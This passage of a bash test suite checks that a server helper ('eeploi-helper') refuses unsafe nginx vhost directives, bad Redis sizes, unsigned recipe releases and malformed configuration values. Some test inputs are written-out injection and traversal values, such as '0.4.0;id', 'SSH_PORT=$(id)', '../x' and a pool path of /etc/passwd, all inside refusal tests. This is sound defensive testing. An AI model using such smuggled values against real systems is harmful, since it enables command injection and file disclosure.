  'uwsgi_cache_path /tmp/u keys_zone=u:1m' 'js_import /home/ploi/shop.example/main.js' 'js_path /home/ploi' 'perl_modules /home/ploi/perl' \
  'perl_require shop.pm' 'xslt_stylesheet /home/ploi/x.xslt' 'geoip_country /home/ploi/GeoIP.dat' 'content_by_lua_file /home/ploi/x.lua'; do
  paths_vhost "    $line;"
  set_root refuse "${line%% *} is refused" "a vhost with ${line%% *}, which eeploi doesn't allow"
done
paths_vhost "    fastcgi_cache shop;
    proxy_cache_valid 200 1m;
    fastcgi_cache_key \$scheme\$host\$request_uri;"
set_root ok "a cache zone a vhost only uses is fine" "root $NEW_ROOT;"
paths_vhost "    include $WORK/nested-perl.conf;"
printf 'perl_modules /home/ploi/perl;\n' > "$WORK/nested-perl.conf"
set_root refuse "Perl in an included file" "a vhost with perl_modules, which eeploi doesn't allow"
paths_vhost "    include $WORK/nested-cert.conf;"
printf 'ssl_certificate /etc/letsencrypt/live/shop.example/fullchain.pem;\n' > "$WORK/nested-cert.conf"
set_root refuse "a certbot certificate in an included file" "a vhost ssl_certificate outside $WORK"
paths_vhost "    ssl_certificate"$'\r'"/etc/letsencrypt/live/shop.example/fullchain.pem;"
set_root refuse "a carriage return before a certificate" "a vhost ssl_certificate outside $WORK"
SOCK_FROM=/var/run/php/php8.4-fpm.sock SOCK_TO=/run/php/php8.4-fpm-shop_example.sock
paths_vhost "    include $WORK/open-dir/x.conf;"
VHOST="$WORK/vhost-paths" refuse "vhost-set-socket: an open include" "a vhost include in a folder that is not root-owned" \
  vhost-set-socket shop.example "$SOCK_FROM" "$SOCK_TO"
paths_vhost "    include fastcgi_params;
    error_log $WORK/log-nginx/linked.log;"
VHOST="$WORK/vhost-paths" refuse "vhost-set-socket: a log that is a link" "a vhost log that is a link or not a file" \
  vhost-set-socket shop.example "$SOCK_FROM" "$SOCK_TO"
paths_vhost "    include fastcgi_params;"
VHOST="$WORK/vhost-paths" ok "vhost-set-socket: includes all root's" "run: nginx -t" \
  vhost-set-socket shop.example "$SOCK_FROM" "$SOCK_TO"
ok "vhost-set-socket: a dry run says it checks" "check: the vhost's includes and logs" vhost-set-socket shop.example "$SOCK_FROM" "$SOCK_TO"
ok "vhost-set-root: a dry run says it checks" "check: the vhost's includes and logs" vhost-set-root shop.example "$OLD_ROOT" "$NEW_ROOT"
paths_vhost "    add_header X-A a#; include $WORK/open-dir/x.conf;"
set_root refuse "a # inside a word is no comment to nginx" "a vhost line with a # inside a word can't be read safely"
paths_vhost "    add_header X-A a; # include $WORK/open-dir/x.conf;"
set_root ok "a # after a ; is a comment" "root $NEW_ROOT;"
paths_vhost "    \"include\" $WORK/open-dir/x.conf;"
set_root refuse "a quoted include name" "a vhost include in a folder that is not root-owned"
paths_vhost "    'error_log' /home/ploi/shop.example/error.log;"
set_root refuse "a quoted log name" "a vhost log outside $WORK/log-nginx"
paths_vhost "    add_header X-A '
    #'; include $WORK/open-dir/x.conf;"
VHOST="$WORK/vhost-paths" refuse "a quote open over two lines" "a vhost line with an open quote can't be read safely" \
  vhost-set-root shop.example "$OLD_ROOT" /home/eeploi/shop.example/current/public

echo "== vhost-write: only index.php runs (D-49)"
# The vhost vhost-write writes, as a file: what its dry run prints before the write line, without the indent.
ERR_TO=/dev/null call vhost-write shop.example shop_example 8.4
sed -n '/^write: /q; s/^  //p' <<< "$OUT" > "$WORK/vhost-written"
# index.php's block comes first: nginx takes the first regex location that matches.
# shellcheck disable=SC2016 # nginx's own variables
INDEX_ONLY='    location ~ ^/index\.php(/|$) {
        fastcgi_pass unix:/run/php/php8.4-fpm-shop_example.sock;
        fastcgi_param SCRIPT_FILENAME $realpath_root$fastcgi_script_name;
        include fastcgi_params;
        fastcgi_hide_header X-Powered-By;
    }

    location ~ \.php$ {
        return 404;
    }'
if [[ $(< "$WORK/vhost-written") == *"$INDEX_ONLY"* ]]; then pass; else failure "index.php to PHP, every other .php address 404" "$(< "$WORK/vhost-written")"; fi
# The line vhost-set-socket finds and changes, matched as it matches it: exactly one.
check "one fastcgi_pass line, the one vhost-set-socket changes" \
  test "$(grep -cE '^[[:space:]]*fastcgi_pass unix:/run/php/php8\.4-fpm-shop_example\.sock;[[:space:]]*$' "$WORK/vhost-written")" = 1

echo "== vhost-write: what nginx runs (D-49)"
# The written vhost's server block for port 443 in a real nginx, run as this user on a socket in $WORK,
# stopped by cleanup. Only what ties it to a server changes: listen, http2, certificates, root and logs.
# Every location stays. No PHP-FPM listens on the site's socket, so a request nginx hands to PHP answers 502.
if ! command -v nginx > /dev/null; then
  failure "nginx, for the vhost tests" "nginx is not installed"
else
  NG=$WORK/ngx
  mkdir -p "$NG/public/storage"
  for f in index.php other.php storage/x.php; do printf '<?php echo "ran";\n' > "$NG/public/$f"; done
  : > "$NG/fastcgi_params"
  sed -e '1,/^}$/d' -e "s#^    listen 443 ssl;#    listen unix:$NG/http.sock;#" \
    -e '/listen \[::\]:443/d' -e '/http2 on;/d' -e '/ssl_certificate/d' \
    -e "s#/srv/eeploi/shop_example/shop.example/current/public#$NG/public#" -e "s#/srv/eeploi/shop_example#$NG#" \
    -e "s#/var/log/nginx/#$NG/#" "$WORK/vhost-written" > "$NG/site.conf"
  check "nginx: every location as written" test "$(sed -n '/location \/ {/,$p' "$NG/site.conf")" = "$(sed -n '/location \/ {/,$p' "$WORK/vhost-written")"
  # Paths are relative to $NG. Debian's nginx has its temp folders in /var/lib/nginx, which only root may make.
  cat > "$NG/nginx.conf" <<'CONF'
pid nginx.pid;
events {}
http {
    client_body_temp_path body;
    proxy_temp_path proxy;
    fastcgi_temp_path fastcgi;
    uwsgi_temp_path uwsgi;
    scgi_temp_path scgi;
    include site.conf;
}
CONF
  # Its output to a file: a command substitution would wait for the daemon, were it to keep stderr open.
  if nginx -p "$NG/" -c nginx.conf -e error.log > "$NG/start.out" 2>&1; then pass; else failure "nginx: starts" "$(cat "$NG/start.out")"; fi
  # answer <path> <code>: nginx answers the path with that status.
  answer() {
    local got
    got=$(curl -s -o /dev/null -w '%{http_code}' --unix-socket "$NG/http.sock" "http://shop.example$1")
    if [ "$got" = "$2" ]; then pass; else failure "nginx: $1 answers $2" "got $got"; fi
  }
  answer / 502
  answer /index.php 502
  answer /other.php 404
  answer /storage/x.php 404
fi

echo "== releases-own"
ok "chown below the site's releases, from inside its folder, in one walk" "run: cd $SITE
run: find releases -depth ( -user root -o -user eeploi ) ( -type d -o -links 1 ) -execdir chown -h shop_example: -- {} +" \
  releases-own shop_example
AS=deploy ETC_DIR="$WORK/etc-conf" ok "the configured deploy user" "-user root -o -user deploy )" releases-own shop_example
lacks "no chown that walks on its own" "chown -R" releases-own shop_example
ok "only with hard link protection" "check: fs.protected_hardlinks is 1" releases-own shop_example
ok "the site's own domain from the registry" "run: cd /srv/eeploi/shop_www/www.shop.example" releases-own shop_www
refuse "releases-own for an unlisted user" "alex_web is not an eeploi site user" releases-own alex_web
refuse "releases-own for root" "reserved name, not a site user: root" releases-own root
refuse "releases-own for a site user in sudo" "in other groups too" releases-own shop_sudo
refuse "releases-own without a user" "usage: releases-own <user>" releases-own
refuse "releases-own with a path" "usage" releases-own shop_example /srv/eeploi/shop_example/shop.example/releases
AS=ploi refuse "releases-own from ploi" "run through sudo as the deploy user eeploi" releases-own shop_example

echo "== first line"
check "the first line names /bin/bash, never a bash on PATH" grep -qxF '#!/bin/bash' <(head -n 1 "$HELPER")

echo "== registry_lock makes its folder first"
# Dry runs skip the lock, so this reads the function itself: root_dir comes before the lock file opens.
lock_fn=$(sed -n '/^registry_lock() {/,/^}/p' "$HELPER")
# shellcheck disable=SC2016 # the literal $ETC of the helper's own lines
if [[ $lock_fn == *'root_dir "$ETC/sites"'*'exec 9> "$ETC/sites/.lock"'* ]]; then pass; else failure "registry_lock: root_dir before the lock file" "$lock_fn"; fi

echo "== vhost-remove: every check before anything goes"
AS=ploi call vhost-remove shop.example
if [ "$CODE" -eq 64 ] && [[ $OUT == *"$GATE"* && $OUT != *"rm -f"* ]]; then pass; else
  failure "vhost-remove of a site's vhost from ploi removes nothing" "exit $CODE
$OUT"; fi
ETC_DIR="$WORK/etc-reg-writable" call vhost-remove shop.example
if [ "$CODE" -eq 64 ] && [[ $OUT == *"untrusted site registry"* && $OUT != *"rm -f"* ]]; then pass; else
  failure "vhost-remove with an untrusted registry removes nothing" "exit $CODE
$OUT"; fi
ok "vhost-remove of a site's vhost" "run: rm -f /etc/nginx/sites-enabled/shop.example /etc/nginx/sites-available/shop.example" vhost-remove shop.example
AS=ploi refuse "vhost-remove of a panel's vhost from ploi" "$GATE" vhost-remove example.com
AS=ploi call supervisor-remove eeploi-shop.example-a
if [ "$CODE" -eq 64 ] && [[ $OUT != *"rm -f"* ]]; then pass; else failure "supervisor-remove from ploi removes nothing" "$OUT"; fi
ETC_DIR="$WORK/etc-reg-writable" call supervisor-remove eeploi-shop.example-a
if [ "$CODE" -eq 64 ] && [[ $OUT != *"rm -f"* ]]; then pass; else failure "supervisor-remove with an untrusted registry removes nothing" "$OUT"; fi

echo "== php-pool-write: one pool per site"
cp -p "$WORK/etc-sites/sites/shop_other" "$WORK/shop_other.saved"
printf 'DOMAIN=other.example\nPOOL=/etc/php/8.3/fpm/pool.d/eeploi-shop_other.conf\n' > "$WORK/etc-sites/sites/shop_other"
ok "a new version: the old pool goes after the new one passes" "run: php-fpm8.4 -t
run: rm -f /etc/php/8.3/fpm/pool.d/eeploi-shop_other.conf
run: php-fpm8.3 -t" php-pool-write 8.4 shop_other
ok "a new version: the registry lists the new pool only" "  DOMAIN=other.example
  POOL=/etc/php/8.4/fpm/pool.d/eeploi-shop_other.conf
write:" php-pool-write 8.4 shop_other
ok "a new version: both versions reload" "run: service php8.4-fpm reload
run: service php8.3-fpm reload" php-pool-write 8.4 shop_other
lacks "the same version removes nothing" "rm -f" php-pool-write 8.3 shop_other
lacks "the same version reloads only itself" "php8.4" php-pool-write 8.3 shop_other
printf 'DOMAIN=other.example\nPOOL=/etc/php/8.3/fpm/pool.d/eeploi-shop_example.conf\n' > "$WORK/etc-sites/sites/shop_other"
refuse "a listed pool of another site" "invalid POOL in" php-pool-write 8.4 shop_other
printf 'DOMAIN=other.example\nPOOL=/etc/passwd\n' > "$WORK/etc-sites/sites/shop_other"
refuse "a listed pool outside pool.d" "invalid POOL in" php-pool-write 8.4 shop_other
cp -p "$WORK/shop_other.saved" "$WORK/etc-sites/sites/shop_other"
# The real run: the old pool is kept until the old version's test passes, and put back with the new one.
sed -n '/^  php-pool-write)$/,/^  self-update)$/p' "$HELPER" > "$WORK/php-pool-write.txt"
check "php-pool-write puts both pools back when the old version fails its test" \
  grep -qF "mv -f \"${D}old_backup\" \"${D}old\"" "$WORK/php-pool-write.txt"

echo "== the registry: one scan per call, the lock around Supervisor's check and write"
check "registry_user is gone" bash -c "! grep -q 'registry_user' '$HELPER'"
check "the scan runs once per call" grep -qF "[ ${D}REG_SCANNED -eq 0 ] || return 0" "$HELPER"
check "a site user is checked once per call" grep -qF "SITE_USER_OK=\"ok:${D}1\"" "$HELPER"
sed -n '/^  supervisor-write)$/,/^  supervisor-remove)$/p' "$HELPER" > "$WORK/supervisor-write.txt"
lock_line=$(grep -n '^    registry_lock$' "$WORK/supervisor-write.txt" | cut -d: -f1)
find_line=$(grep -n 'registry_find "SUPERVISOR=' "$WORK/supervisor-write.txt" | cut -d: -f1)
put_line=$(grep -nF "| put \"${D}file\" 644" "$WORK/supervisor-write.txt" | cut -d: -f1)
unlock_line=$(grep -n '^    registry_unlock ;;$' "$WORK/supervisor-write.txt" | cut -d: -f1)
if [ -n "$lock_line" ] && [ "$lock_line" -lt "$find_line" ] && [ "$find_line" -lt "$put_line" ] && [ "$put_line" -lt "$unlock_line" ]; then pass; else
  failure "supervisor-write: lock, check, write, unlock" "$lock_line $find_line $put_line $unlock_line"; fi

echo "== db-create socket login: the site-user stand-in only"
{ echo 'uid=1001'; db_state 0 0 0 0 0 0 0; } > "$WORK/db-with-uid"
DBSTATE="$WORK/db-with-uid" refuse "no uid line in the database state" "cannot read the mysql checks: uid=1001" db-create mysql $S $S socket
check "db_unix_user is gone" bash -c "! grep -q 'db_unix_user' '$HELPER'"

echo "== Redis per site"
ok "redis unit" "write: /etc/systemd/system/eeploi-redis@.service (644)" redis-create shop_example
ok "redis unit runs as the site user" "  User=%i
  Group=%i
  ExecStart=/usr/bin/redis-server /etc/eeploi/redis/%i.conf --supervised systemd --daemonize no" redis-create shop_example
ok "redis config" "  port 0
  unixsocket /srv/eeploi/shop_example/.redis/redis.sock
  unixsocketperm 600
  dir /srv/eeploi/shop_example/.redis
  appendonly yes
  maxmemory 128mb
  maxmemory-policy noeviction
  enable-module-command no
  enable-debug-command no
write: $WORK/etc-sites/redis/shop_example.conf (644)" redis-create shop_example
for line in MemorySwapMax=0 NoNewPrivileges=yes PrivateTmp=yes PrivateDevices=yes ProtectSystem=strict ProtectHome=yes \
  ProtectKernelTunables=yes ProtectKernelModules=yes ProtectKernelLogs=yes ProtectControlGroups=yes ProtectClock=yes \
  ProtectHostname=yes RestrictNamespaces=yes RestrictRealtime=yes LockPersonality=yes; do
  ok "redis unit $line" $'\n'"  $line"$'\n' redis-create shop_example
done
# Only Unix sockets: its own socket and systemd's notify socket both are.
ok "redis unit: Unix sockets only" $'\n'"  RestrictAddressFamilies=AF_UNIX"$'\n' redis-create shop_example
ok "redis unit: notify through systemd's Unix socket" "  Type=notify" redis-create shop_example
lacks "redis unit allows no network family" "AF_INET" redis-create shop_example
ok "redis drop-in" "  [Service]
  MemoryMax=164M
write: /etc/systemd/system/eeploi-redis@shop_example.service.d/memory.conf (644)" redis-create shop_example
ok "redis reload" "run: systemctl daemon-reload" redis-create shop_example
ok "redis folder made by the site user" "run: runuser -u shop_example -- install -d -m 700 /srv/eeploi/shop_example/.redis" redis-create shop_example
ok "redis in the registry" "  REDIS_CONF=$WORK/etc-sites/redis/shop_example.conf
  REDIS_UNIT=eeploi-redis@shop_example.service
  REDIS_DROPIN=/etc/systemd/system/eeploi-redis@shop_example.service.d/memory.conf
  REDIS_SOCKET=/srv/eeploi/shop_example/.redis/redis.sock" redis-create shop_example
ok "redis prepared, stopped" "prepared: Redis of site user shop_example, 128 MB, stopped" redis-create shop_example
for text in 'systemctl start' 'systemctl enable' 'systemctl restart' 'enable --now'; do
  lacks "redis-create starts nothing: no $text" "$text" redis-create shop_example
done
for text in 'chown' 'install -d -o root -g root -m 755 /srv'; do
  lacks "redis-create: root writes nothing in the home: no $text" "$text" redis-create shop_example
done
ok "redis size 32" "  maxmemory 32mb" redis-create shop_example 32
ok "redis cap at 32" "  MemoryMax=68M" redis-create shop_example 32
ok "redis size 1024" "  maxmemory 1024mb" redis-create shop_example 1024
ok "redis cap at 1024" "  MemoryMax=1060M" redis-create shop_example 1024
ok "redis size 256" "prepared: Redis of site user shop_example, 256 MB" redis-create shop_example 256
SYS="$WORK/system-redis-on" ok "a running Redis restarts on a new size" "run: systemctl restart eeploi-redis@shop_example" redis-create shop_example 64
SYS="$WORK/system-redis-on" ok "the registry after the restart" "run: systemctl restart eeploi-redis@shop_example
  # Written by eeploi-helper" redis-create shop_example 64
SYS="$WORK/system-redis-on" ok "restarted" "prepared: Redis of site user shop_example, 64 MB, restarted" redis-create shop_example 64
# Kept before anything is rewritten, and put back on a failed restart: the template too.
sed -n '/^  redis-create)$/,/^  redis-start)$/p' "$HELPER" > "$WORK/redis-create.txt"
# line_of <text>: the line number of the first line in redis-create that has the text.
line_of() { grep -nF -- "$1" "$WORK/redis-create.txt" | head -1 | cut -d: -f1; }
keep_line=$(line_of "keep \"${D}REDIS_TEMPLATE\" \"${D}conf\" \"${D}dropin\"")
template_line=$(line_of "put \"${D}REDIS_TEMPLATE\"")
restart_line=$(line_of "systemctl restart \"${D}unit\" 2>&1")
registry_line=$(line_of "registry_edit \"${D}1\" set \"REDIS_UNIT=")
if [ -n "$keep_line" ] && [ -n "$template_line" ] && [ "$keep_line" -lt "$template_line" ] && [ "$restart_line" -lt "$registry_line" ]; then pass; else
  failure "redis-create: keep the template first, the registry after the restart" "$keep_line $template_line $restart_line $registry_line"; fi
SYS="$WORK/system-no-redis" ok "redis-create without redis-server" "prepared: Redis of site user shop_example" redis-create shop_example
for bad in 31 1025 0 64mb 64.5 ' 64' 064 -64 '' 1e3 'x'; do
  refuse "redis size '$bad'" "the Redis size must be a whole number of MB from 32 to 1024: $bad" redis-create shop_example "$bad"
done
refuse "redis-create extra argument" "usage" redis-create shop_example 64 x
ok "redis-start" "run: systemctl enable --now eeploi-redis@shop_example" redis-start shop_example
ok "redis-stop" "run: systemctl disable --now eeploi-redis@shop_example" redis-stop shop_example
refuse "redis-start before redis-create" "no Redis for site user shop_other yet: run redis-create first" redis-start shop_other
SYS="$WORK/system-no-redis" refuse "redis-start without redis-server" "Redis is not installed on this server (no /usr/bin/redis-server): install the redis-server package first" redis-start shop_example
for sub in redis-create redis-start redis-stop; do
  refuse "$sub for an unlisted user" "alex_web is not an eeploi site user" "$sub" alex_web
  for reserved in root eeploi redis; do
    refuse "$sub for $reserved" "reserved name, not a site user: $reserved" "$sub" "$reserved"
  done
  refuse "$sub for www-data" "invalid site user: www-data" "$sub" www-data
  refuse "$sub for a site user in sudo" "in other groups too" "$sub" shop_sudo
  refuse "$sub without a user" "usage" "$sub"
  AS=ploi refuse "$sub from ploi" "$GATE" "$sub" shop_example
done
refuse "redis-start extra argument" "usage" redis-start shop_example now
refuse "redis-stop extra argument" "usage" redis-stop shop_example now

echo "== redis-create: a site's Redis starts before Supervisor and stops after it (D-50)"
# The template redis-create writes, as a file: what its dry run prints before its first write line, the
# template's, without the indent.
ERR_TO=/dev/null call redis-create shop_example
sed -n '/^write: /q; s/^  //p' <<< "$OUT" > "$WORK/redis-unit"
REDIS_UNIT_SECTION=$(sed -n '/^\[Unit\]$/,/^\[/p' "$WORK/redis-unit")
if grep -qx 'Before=supervisor.service' <<< "$REDIS_UNIT_SECTION"; then pass; else
  failure "redis unit: Before=supervisor.service in [Unit]" "$(< "$WORK/redis-unit")"; fi
# Ordering only: nothing that pulls in, stops or restarts Supervisor with a site's Redis.
if ! grep -qE '^(Requires|Requisite|Wants|BindsTo|PartOf|Upholds)=.*supervisor' "$WORK/redis-unit"; then pass; else
  failure "redis unit: ordering only, nothing that ties it to Supervisor" "$(< "$WORK/redis-unit")"; fi
# redis-create's own test before it writes the template, run with redis_unit against a file: an older
# template (this one without Before=) is rewritten, the same one is left alone.
{
  sed -n '/^redis_unit() {$/,/^}$/p' "$HELPER"
  grep -F "! redis_unit | cmp -s - \"${D}REDIS_TEMPLATE\"; then" "$WORK/redis-create.txt"
  echo 'echo rewrite; else echo same; fi'
} > "$WORK/redis-rewrite.sh"
grep -vx 'Before=supervisor.service' "$WORK/redis-unit" > "$WORK/redis-unit-older"
check "redis-create rewrites an older template" \
  test "$(env -i PATH="$PATH" REDIS_TEMPLATE="$WORK/redis-unit-older" bash "$WORK/redis-rewrite.sh")" = rewrite
check "redis-create leaves the same template alone" \
  test "$(env -i PATH="$PATH" REDIS_TEMPLATE="$WORK/redis-unit" bash "$WORK/redis-rewrite.sh")" = same

echo "== recipe-run: arguments and the recipes key"
check "minisign, for the recipe-run tests" command -v minisign
check "jq, for the bin/release tests" command -v jq
# A test key pair for recipes releases, made here (never the real one), and a copy of the helper with it.
# Ed25519, the only kind the helper takes: minisign 2 makes an SLH-DSA key unless -E asks for Ed25519;
# minisign 0.11 has no -E and makes Ed25519 only.
RKEY="$WORK/recipes-key"
KEYGEN=(minisign -G -W)
if grep -q '^-E ' <<< "$(minisign -h 2>&1)"; then KEYGEN+=(-E); fi
for k in "$RKEY" "$RKEY-other"; do
  "${KEYGEN[@]}" -p "$k.pub" -s "$k.sec" > /dev/null
  check "test key ${k##*/}: Ed25519 (RW…), as the helper takes" grep -qxE 'RW[A-Za-z0-9+/]{54}' "$k.pub"
done
TEST_KEY=$(sed -n 2p "$RKEY.pub")
sed "s#^RECIPES_PUBKEY=.*#RECIPES_PUBKEY='$TEST_KEY'#" "$HELPER" > "$WORK/recipes-helper"
sed "s#^RECIPES_PUBKEY=.*#RECIPES_PUBKEY='RWQ-not-a-key'#" "$HELPER" > "$WORK/recipes-badkey-helper"
# The files of a test release, as the recipes lay them out. Never run: a dry run only prints them.
# rfile <path> <text>: one file in the release's source folder ($WORK/rsrc, or RSRC).
rfile() {
  local src=${RSRC:-$WORK/rsrc}
  mkdir -p "$src/$(dirname "$1")"
  printf '%b' "$2" > "$src/$1"
}
rfile stack/start.sh '#!/usr/bin/env bash\n# eeploi provisioning for {name}. Run once as root on a fresh Ubuntu {version}.\nset -euo pipefail\n'
# The $ in the test files is for their own shell: a dry run never runs them.
# shellcheck disable=SC2016
rfile stack/values.sh 'DEPLOY_USER={user}\nSSH_PORT={port}\nPHP={php}\n. /etc/os-release; [ "$VERSION_ID" = "{version}" ]\n'
rfile first-boot/start.sh 'curl {report_url}\n'
rfile first-boot/00-lock-root.sh 'echo lock-root {report_url}\n'
rfile first-boot/00-lock-root.check.sh 'echo check-lock-root\n'
rfile stack/00-apt-retries.sh 'echo apt-retries\n'
rfile stack/00-apt-retries.check.sh 'echo check-apt-retries\n'
rfile ubuntu-26.04/01-packages.sh 'apt-get install {database}\n'
# shellcheck disable=SC2016 # bash's own braces, not placeholders
rfile stack/07-updates.sh 'echo "${distro_id}" "$nrconf{restart}"\n'
# shellcheck disable=SC2016
rfile stack/07-updates.check.sh 'echo check-updates $PHP\n'
# shellcheck disable=SC2016
rfile stack/09-logs.sh 'echo logs $DEPLOY_USER\n'
rfile stack/09-logs.check.sh 'echo check-logs\n'
rfile stack/fingerprint.sh 'echo fingerprint\n'
RELEASE_STEPS='first-boot first-boot/00-lock-root.sh
always stack/00-apt-retries.sh
window ubuntu-26.04/01-packages.sh
always stack/07-updates.sh
always stack/09-logs.sh'
RELEASE_FILES='stack/start.sh first-boot/start.sh stack/values.sh first-boot/00-lock-root.check.sh stack/00-apt-retries.check.sh stack/07-updates.check.sh stack/09-logs.check.sh stack/fingerprint.sh'
rsha() { sha256sum < "$1" | cut -d' ' -f1; }
# rsign <manifest> [<key> [<minisign flags...>]]: its .minisig, with the test key or another.
rsign() {
  rm -f "$1.minisig"
  minisign -S -s "${2:-$RKEY.sec}" "${@:3}" -m "$1" > /dev/null
}
# release <name> [<version> [<provider> [<os> [<min-helper>]]]]: a signed release of the source folder
# in $WORK/rel-<name>: the package, the manifest and its signature.
release() {
  local dir="$WORK/rel-$1" v=${2:-0.4.0} provider=${3:-hetzner} os=${4:-ubuntu-26.04} min=${5:-1.1.0}
  local src=${RSRC:-$WORK/rsrc} m marker path f
  mkdir -p "$dir"
  m="$dir/recipes-$v-$provider-$os.manifest"
  {
    printf 'format 1\nrelease %s\ntarget %s %s\nmin-helper %s\n' "$v" "$provider" "$os" "$min"
    while read -r marker path; do echo "step $(rsha "$src/$path") $marker 0.1.0 0.4.0 - $path"; done <<< "$RELEASE_STEPS"
    for f in $RELEASE_FILES; do echo "file $(rsha "$src/$f") $f"; done
  } > "$m"
  rpack "$src" "$dir/recipes-$v.tar.gz"
  rsign "$m"
}
# rpack <source folder> <package> [<more paths>]: the release's files from the folder, as a package.
rpack() {
  # shellcheck disable=SC2046,SC2086 # the paths have no spaces
  (cd "$1" && COPYFILE_DISABLE=1 tar -czf "$2" $(cut -d' ' -f2 <<< "$RELEASE_STEPS") $RELEASE_FILES ${3:-} 2> /dev/null)
}
# remanifest <name> <command...>: the good release (or $WORK/rel-$FROM), its manifest changed by the
# command (a filter), then signed again.
remanifest() {
  local name=$1 m="$WORK/rel-$1/recipes-0.4.0-hetzner-ubuntu-26.04.manifest" from="$WORK/rel-${FROM:-good}"
  shift
  cp -R "$from" "$WORK/rel-$name"
  "$@" < "$from/${m##*/}" > "$m"
  rsign "$m"
}
release good
release os24 0.4.0 hetzner ubuntu-24.04
release do2 0.4.0 do-2
release v041 0.4.1
release v0101 0.10.1
# recipes_dir <name> <recipes.conf text> [<helper.conf text>]: an /etc/eeploi of its own.
recipes_dir() {
  mkdir -p "$WORK/etc-recipes-$1"
  chmod 755 "$WORK/etc-recipes-$1"
  printf '%b' "$2" > "$WORK/etc-recipes-$1/recipes.conf"
  [ -z "${3:-}" ] || printf '%b' "$3" > "$WORK/etc-recipes-$1/helper.conf"
}
recipes_dir good '# Written by step 0 of the eeploi recipes. KEY=value, each key once.\nDEPLOY_USER=eeploi\nSSH_PORT=22\nPHP=8.4\nPROVIDER=hetzner\n'
printf 'NAME="Ubuntu"\nVERSION_ID="26.04"\nID=ubuntu\nID_LIKE=debian\nPRETTY_NAME="Ubuntu 26.04 LTS"\n' > "$WORK/os-release"
mkdir -p "$WORK/recipes-none"
# recipe <ok|refuse> <name> <expected> <args...>: with the good values file and the fake recipes key.
recipe() { local kind=$1; shift; ETC_DIR=${ETC_DIR:-$WORK/etc-recipes-good} BIN=${BIN:-$WORK/recipes-helper} "$kind" "$@"; }
recipe ok "first line" "recipe-run 0.4.0 hetzner ubuntu-26.04" recipe-run 0.4.0 hetzner
recipe ok "manifest for the provider and OS" "download: https://github.com/eeploi/recipes/releases/download/v0.4.0/recipes-0.4.0-hetzner-ubuntu-26.04.manifest" recipe-run 0.4.0 hetzner
recipe ok "its signature" "download: https://github.com/eeploi/recipes/releases/download/v0.4.0/recipes-0.4.0-hetzner-ubuntu-26.04.manifest.minisig" recipe-run 0.4.0 hetzner
recipe ok "the package" "download: https://github.com/eeploi/recipes/releases/download/v0.4.0/recipes-0.4.0.tar.gz" recipe-run 0.4.0 hetzner
recipe ok "verified with the recipes key, not the helper's" "check: minisign -V -H -q -P $TEST_KEY -m recipes-0.4.0-hetzner-ubuntu-26.04.manifest" recipe-run 0.4.0 hetzner
recipe ok "logged" "log: eeploi-helper: eeploi: recipe-run 0.4.0 hetzner" recipe-run 0.4.0 hetzner
sed "s#^RECIPES_PUBKEY=.*#RECIPES_PUBKEY='RWS...REPLACE_WITH_RECIPES_KEY'#" "$HELPER" > "$WORK/recipes-placeholder-helper"
BIN="$WORK/recipes-placeholder-helper" recipe refuse "placeholder recipes key" "no recipes key in this build (RECIPES_PUBKEY is the placeholder), recipe-run refused" recipe-run 0.4.0 hetzner
# The helper itself carries the real recipes key: a release signed with the test key fails its check.
REAL_RECIPES_KEY=$(sed -n "s/^RECIPES_PUBKEY='\\(.*\\)'$/\\1/p" "$HELPER")
BIN="$HELPER" recipe refuse "the built-in recipes key" "check: minisign -V -H -q -P $REAL_RECIPES_KEY -m" recipe-run 0.4.0 hetzner
BIN="$HELPER" recipe refuse "the built-in key refuses a test release" "signature check failed: recipes-0.4.0-hetzner-ubuntu-26.04.manifest, nothing ran" recipe-run 0.4.0 hetzner
check "the built-in recipes key is not the test key" test "$REAL_RECIPES_KEY" != "$TEST_KEY"
BIN="$WORK/recipes-badkey-helper" recipe refuse "malformed recipes key" "invalid recipes key in this build, recipe-run refused" recipe-run 0.4.0 hetzner
recipe refuse "no arguments" "usage: recipe-run <version> <provider>" recipe-run
recipe refuse "no provider" "usage: recipe-run <version> <provider>" recipe-run 0.4.0
recipe refuse "extra argument" "usage: recipe-run <version> <provider>" recipe-run 0.4.0 hetzner x
for v in 0.4 v0.4.0 0.4.0.1 00.4.0 0.04.0 '0.4.0 ' '0.4.0;id' 10000.0.0 ''; do
  recipe refuse "version '$v'" "invalid version: $v" recipe-run "$v" hetzner
done
# Provider names the rule refuses: as the argument and as PROVIDER in recipes.conf, tested alike.
BAD_PROVIDERS=(Hetzner -hetzner hetzner- 'het zner' ../x 'a/b' '"hetzner"' '' "$(printf 'a%.0s' {1..33})")
for p in "${BAD_PROVIDERS[@]}"; do
  recipe refuse "provider '$p'" "invalid provider: $p" recipe-run 0.4.0 "$p"
done
recipes_dir provdash 'PROVIDER=do-2\nDEPLOY_USER=eeploi\nSSH_PORT=22\nPHP=8.4\n'
ETC_DIR="$WORK/etc-recipes-provdash" RDL="$WORK/rel-do2" recipe ok "provider with a dash and digits, PROVIDER first" "recipe-run 0.4.0 do-2 ubuntu-26.04" recipe-run 0.4.0 do-2
AS=ploi recipe refuse "only the deploy user" "$GATE" recipe-run 0.4.0 hetzner

echo "== recipe-run: the values file"
recipes_dir deploy 'DEPLOY_USER=deploy\nSSH_PORT=22\nPHP=8.4\nPROVIDER=hetzner\n' 'DEPLOY_USER=deploy\n'
recipes_dir port 'DEPLOY_USER=eeploi\nSSH_PORT=10000\nPHP=8.3\nPROVIDER=hetzner\n'
recipes_dir porttop 'PHP=8.4\nPROVIDER=hetzner\nSSH_PORT=32767\nDEPLOY_USER=eeploi\n'
recipes_dir mismatch 'DEPLOY_USER=deploy\nSSH_PORT=22\nPHP=8.4\nPROVIDER=hetzner\n'
recipes_dir mismatch2 'DEPLOY_USER=eeploi\nSSH_PORT=22\nPHP=8.4\nPROVIDER=hetzner\n' 'DEPLOY_USER=deploy\n'
recipes_dir root 'DEPLOY_USER=root\nSSH_PORT=22\nPHP=8.4\nPROVIDER=hetzner\n'
recipes_dir baduser 'DEPLOY_USER=Eeploi\nSSH_PORT=22\nPHP=8.4\nPROVIDER=hetzner\n'
recipes_dir extra 'DEPLOY_USER=eeploi\nSSH_PORT=22\nPHP=8.4\nPATH=/tmp\n'
recipes_dir space 'DEPLOY_USER=eeploi\nSSH_PORT = 22\nPHP=8.4\n'
recipes_dir export 'DEPLOY_USER=eeploi\nexport SSH_PORT=22\nPHP=8.4\n'
# shellcheck disable=SC2016 # the literal $(id) is the point: it must never run
recipes_dir inject 'DEPLOY_USER=eeploi\nSSH_PORT=$(id)\nPHP=8.4\n'
